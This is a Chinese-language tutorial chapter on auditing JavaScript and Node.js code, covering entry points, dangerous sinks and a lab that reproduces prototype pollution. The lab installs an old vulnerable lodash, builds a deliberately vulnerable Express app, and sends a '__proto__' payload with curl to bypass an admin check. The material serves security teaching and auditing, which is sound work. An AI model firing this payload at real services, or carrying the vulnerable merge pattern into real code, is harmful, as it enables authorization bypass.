JS 审计
========================================

本节导学
----------------------------------------
- 学完能在一个 JS 仓库里圈定入口、列出 Sink、判断哪条输入能到达哪个 Sink，并至少复现一次原型链污染。
- 需要的前置知识：HTTP 与路由（``info`` 章）、原型链与 ``__proto__``、``npm`` 基本用法。
- 在真实工作中的位置：JS 审计的产出不是"可疑文件列表"，而是"输入点到 Sink 的可达路径"。评审时能讲清路径，漏洞才算成立。
- 本节讲 JS 特有的 Sink 与验证方法；Python 版见 ``audit/python``，自动化接入见 ``audit/automation``。

原理
----------------------------------------
JS 的问题集中在两处：动态特性（对象可以任意扩展、函数可以作为字符串执行）与同构（同一份代码在浏览器与服务端都跑）。前者让"看起来只是合并配置"的操作能改写全局对象，后者让只在前端做的校验变成服务端的漏洞。

生活化类比：JS 的对象像一张所有人共用的便签墙，你在自己那张上写了"角色=管理员"，但如果写的是"所有便签墙的角色=管理员"，别人的也会跟着变。原型链污染就是写错了便签的作用域。

因果链：输入进入 ``req.body`` 或 ``req.query`` → 经过 ``merge``/``assign``/``JSON.parse`` 等对象操作 → 键名 ``__proto__`` 被递归写入原型 → 下游任何读该属性的判断（鉴权、模板、子进程参数）都取到被改写的值。这条链的关键不是输入有多恶意，而是中间那次"深度合并"。

分类与判断
----------------------------------------
- Node 后端：Express / Koa / Nest 等框架，代码在服务端执行，危害与其它后端语言一致。
- 前端脚本：逻辑在浏览器中，重点在鉴权前置、DOM 型 XSS、敏感信息硬编码。
- 同构应用（SSR）：同一份代码两端执行，服务端渲染路径也会成为注入点。
- 判断依据：看 ``package.json`` 的依赖、构建配置（webpack/vite）与入口文件。
- 按"输入到 Sink 的可达性"分：直接可控（``req.query`` 直连 ``exec``）、经校验后可控、不可控。判据是中间有没有类型检查或白名单。

入口速查
----------------------------------------
- Express：``app.get`` / ``app.post`` 的路由，输入取 ``req.query`` / ``req.body`` / ``req.params``。
- Koa：``ctx.request`` 与中间件洋葱模型，注意中间件顺序导致的鉴权遗漏。
- Nest：``@Controller`` 与 ``@Get`` / ``@Post`` 装饰器，参数装饰器 ``@Query`` / ``@Body`` / ``@Param``。
- 全局中间件：``app.use`` 的挂载顺序，错误处理中间件是否泄露堆栈。

Sink 一：原型链污染
----------------------------------------
- 危险合并：``lodash.merge``、``Object.assign`` 深层递归实现、自定义的 ``extend``。
- 关键键名：``__proto__``、``constructor``、``prototype``。
- 常见来源：``JSON.parse`` 后的对象直接送入合并函数，或 ``qs`` 解析的结果。
- 触发后果：修改全局对象属性，进而影响模板引擎、子进程参数、鉴权判断。
- 审计方法：搜索 merge / assign / deepCopy，确认是否过滤了 ``__proto__`` 与 ``constructor``。

Sink 二：命令与文件
----------------------------------------
- ``child_process.exec`` / ``execSync`` 走 shell，参数可控即命令注入。
- ``spawn`` / ``fork`` 使用数组参数相对安全，但 ``shell: true`` 时风险再现。
- 文件类：``fs.readFile`` / ``fs.writeFile`` / ``fs.createReadStream`` 的路径拼接。
- ``path.join`` 不会阻止 ``../``，需要 ``path.resolve`` 之后再校验前缀。
- 模板与序列化：``vm.runInNewContext``、``eval``、``new Function``、``serialize-javascript`` 的旧版本。

Sink 三：SSRF 与请求转发
----------------------------------------
- ``axios`` / ``node-fetch`` / ``http.request`` 的目标 URL 来自用户。
- 注意重定向跟随、协议白名单、内网地址段与云元数据地址的过滤。
- 文件协议（``file://``）与 gopher 类协议在部分客户端中可用。

Sink 四：模板注入与 XSS
----------------------------------------
- 服务端模板：EJS 的 ``<%= %>`` 与 ``<%- %>``、Pug 的 ``!{}``、Handlebars 的 ``{{{ }}}``。
- 客户端：``innerHTML`` / ``outerHTML`` / ``document.write`` / ``insertAdjacentHTML``。
- 前端框架绕过：``v-html``、``dangerouslySetInnerHTML``、Angular 的 ``bypassSecurityTrust*``。
- DOM 型：``location.hash`` 直接进入 ``eval`` 或 ``innerHTML``。

客户端逻辑漏洞与依赖
----------------------------------------
- 鉴权只在前端：路由守卫、按钮隐藏、字段只读都不构成服务端校验。
- 关键参数放在前端：价格、数量、角色、``isAdmin`` 由前端提交。
- 敏感信息硬编码：API Key、内网地址、签名盐值出现在打包产物中。
- 依赖：``package.json`` 与 ``package-lock.json`` 要看传递依赖；``npm audit`` 结合 SCA 平台看可达性；sourcemap 暴露完整源码属信息泄露。

前置知识速查
----------------------------------------
- ``req.query`` 是字符串对象，``req.body`` 依赖 body 解析中间件，未挂载时为空。
- ``__proto__`` 在 JSON 里是普通键，但被合并函数递归时会写到原型上。

环境准备
----------------------------------------
- 一个含危险调用的示例项目 ``REPO``，装好依赖与 Node 18 以上。
- 工具：``npm``、``node``、``grep``/``rg``、浏览器开发者工具。
- 可选：``npm audit`` 与 Semgrep 官方 JS 规则集。

::

    mkdir -p REPO && cd REPO
    npm init -y >/dev/null && npm i lodash@4.17.4 express --silent
    node -e "const _=require('lodash');const o={};_.merge(o,JSON.parse('{\"__proto__\":{\"isAdmin\":true}}'));console.log(({}).isAdmin)"

应看到：``true``，说明原型被改写了。若输出 ``undefined``，说明当前版本已修复该键名过滤，需换旧版本或改用自定义 ``extend`` 复现。

分步实操
----------------------------------------
第一步：圈定目标类型与入口
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：确认是后端、前端还是同构，列出全部路由与中间件顺序。

::

    cat package.json | jq '{name, main, dependencies: (.dependencies|keys)}'
    grep -rnE "app\.(get|post|put|delete)\(|@(Get|Post)\(|router\." --include="*.js" . | head -30
    grep -rn "app.use(" --include="*.js" . | head -20

应看到：依赖里有 ``express`` 或 ``koa``/``nest``；路由列表带路径与处理函数名；中间件挂载顺序可见。
怎么判读：``app.use`` 的顺序就是鉴权生效范围。鉴权中间件挂在路由之后，等于没挂。看到 ``main`` 指向 ``dist/`` 说明源码可能不在仓库里，要先找 sourcemap 或构建产物。

第二步：按 Sink 清单检索
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：用组合正则把危险调用一次扫出来，按文件排序看热点。

::

    rg -n "eval\(|new Function|child_process|execSync|\.merge\(|Object\.assign|__proto__|innerHTML|createReadStream" --glob "*.js" . | head -40
    rg -n --stats "req\.(query|body|params)" --glob "*.js" . | tail -5

应看到：第一条给出一份命中清单；第二条给出输入点的数量与文件分布。
怎么判读：两份结果叠在一起看——输入点多的文件里若同时有 Sink，优先人工读。命中 ``eval`` 不一定是漏洞，要看参数是否可控；命中 ``req.query`` 不一定是入口，要看是否被校验过。

第三步：验证原型链污染
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：写一个最小 Express 应用，把用户 JSON 直接送进 ``merge``，观察鉴权是否被绕过。

::

    cat > demo.js <<'EOF'
    const express = require('express'), _ = require('lodash');
    const app = express(); app.use(express.json());
    app.post('/cfg', (req, res) => { const c = {}; _.merge(c, req.body); res.json(c); });
    app.get('/admin', (req, res) => {
      res.json({ isAdmin: ({}).isAdmin === true });
    });
    app.listen(PORT);
    EOF
    node demo.js & sleep 1
    curl -s -X POST http://TARGET:PORT/cfg -H "Content-Type: application/json" \
      -d '{"__proto__":{"isAdmin":true}}'; echo
    curl -s http://TARGET:PORT/admin; echo

应看到：第二条返回 ``{"isAdmin":true}``，说明同一个进程内所有空对象的 ``isAdmin`` 都变成了真。
怎么判读：这就是"合并函数 + 用户 JSON"的完整利用。修复不是过滤字符串，而是拒绝递归写入原型键（白名单键名或改用无原型的 ``Object.create(null)`` 容器）。若返回 ``false``，说明 ``lodash`` 版本已修，需换依赖或改自定义 extend 复现。

验证与判读
----------------------------------------
- 成功标志：至少一条"输入点 → Sink"的路径可复现，且能说清触发条件与影响面。
- 失败先查三件事：body 解析中间件是否挂载（否则 ``req.body`` 恒为空）；目标路由是否被鉴权中间件保护；依赖版本是否已修复该问题。
- 判读要点：前端校验不算校验。服务端对每个接口都要独立判断权限，不能依赖前端隐藏入口。

常见坑
----------------------------------------
- 只搜 ``eval``：真正的注入点在 ``merge``、模板引擎与路径拼接里。
- 把 ``path.join`` 当安全函数：``../`` 照样穿越，必须 ``resolve`` 后比前缀。
- 忽略 sourcemap：拿到 ``.map`` 等于拿到完整源码，审计范围应包含产物。

练习
----------------------------------------
1. 给你手上任一 Node 项目，用两条正则列出输入点与 Sink，标出同时命中的文件。
2. 把第三步的 ``merge`` 换成 ``Object.assign``，验证是否仍能污染原型，并解释原因。
3. 找一个使用 EJS 的项目，构造 ``<%- %>`` 与 ``<%= %>`` 的差异验证。
4. 综合题：为一条"原型链污染导致鉴权绕过"的发现写完整报告，含路径、复现请求、修复建议与回归用例。

小结
----------------------------------------
原理上，JS 的动态对象与同构执行让"合并配置"能改写全局判断。
判据上，看输入点是否可控、是否经过深度合并或字符串执行。
动作上，先圈入口，再扫 Sink，最后用最小应用复现一次。

参考链接
----------------------------------------
- `OWASP Top 10 <https://owasp.org/www-project-top-ten/>`_
- `Node.js Security Best Practices <https://nodejs.org/en/learn/getting-started/security-best-practices>`_
- `PortSwigger Web Security Academy <https://portswigger.net/web-security>`_
- `Semgrep 规则文档 <https://semgrep.dev/docs/writing-rules/overview>`_
